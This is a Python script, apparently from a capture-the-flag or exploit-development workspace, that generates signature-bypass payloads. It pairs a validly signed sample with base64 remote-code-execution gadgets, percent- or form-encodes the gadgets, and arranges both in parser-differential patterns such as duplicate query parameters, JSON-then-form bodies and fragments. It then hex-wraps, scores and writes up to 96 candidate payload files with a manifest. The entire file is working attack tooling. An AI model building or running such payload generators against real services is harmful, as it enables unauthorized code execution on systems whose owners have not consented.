#!/usr/bin/env python3
"""Build a compact queue for inner URL/form-decoding parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import shutil
import sys
import time
import urllib.parse
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-urlencoded-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def quote_all(data: bytes) -> bytes:
    return b"".join(f"%{byte:02X}".encode("ascii") for byte in data)


def quote_reserved(data: bytes) -> bytes:
    return urllib.parse.quote_from_bytes(data, safe="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789").encode("ascii")


def quote_plus_slash_eq(data: bytes) -> bytes:
    out = data.replace(b"+", b"%2B").replace(b"/", b"%2F").replace(b"=", b"%3D")
    return out


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    encoding = str(rec.get("encoding", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 80
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"qs_valid_then_rce", "valid_inner_then_qs_rce", "json_valid_then_pct_rce"}:
        value += 70
    if pattern in {"qs_rce_then_valid", "pct_rce_then_valid_inner"}:
        value += 35
    if encoding == "reserved":
        value += 45
    if encoding == "all":
        value += 30
    value -= int(rec.get("body_len", 0)) // 500
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"encoding:{rec.get('encoding')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    valid_inner = valid_b64 + valid_digest
    encoders = [
        ("all", quote_all),
        ("reserved", quote_reserved),
        ("plus_slash_eq", quote_plus_slash_eq),
    ]

    patterns = [
        ("qs_valid_then_rce", lambda rce, pct: b"payload=" + valid_b64 + b"&sig=" + valid_digest + b"&payload=" + pct + b"&sig=" + valid_digest),
        ("qs_rce_then_valid", lambda rce, pct: b"payload=" + pct + b"&sig=" + valid_digest + b"&payload=" + valid_b64 + b"&sig=" + valid_digest),
        ("valid_inner_then_qs_rce", lambda rce, pct: valid_inner + b"&payload=" + pct + b"&sig=" + valid_digest),
        ("pct_rce_then_valid_inner", lambda rce, pct: b"payload=" + pct + b"&sig=" + valid_digest + b"&raw=" + valid_inner),
        ("json_valid_then_pct_rce", lambda rce, pct: b'{"payload":"' + valid_b64 + b'","sig":"' + valid_digest + b'"}&next=%7B%22payload%22%3A%22' + pct + b'%22%2C%22sig%22%3A%22' + valid_digest + b'%22%7D'),
        ("fragment_valid_then_pct_rce", lambda rce, pct: valid_inner + b"#payload=" + pct + b"&sig=" + valid_digest),
    ]

    candidates = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for enc_name, encoder in encoders:
            encoded = encoder(rce_b64)
            for pattern_name, builder in patterns:
                inner = builder(rce_b64, encoded)
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{pattern_name}_{enc_name}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_urlencoded",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "encoding": enc_name,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and percent/form-encoded RCE b64 share one decoded inner text",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 48:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_urlencoded_rank"] = idx
        rec["inner_urlencoded_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "encodings": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("encodings", str(rec.get("encoding"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
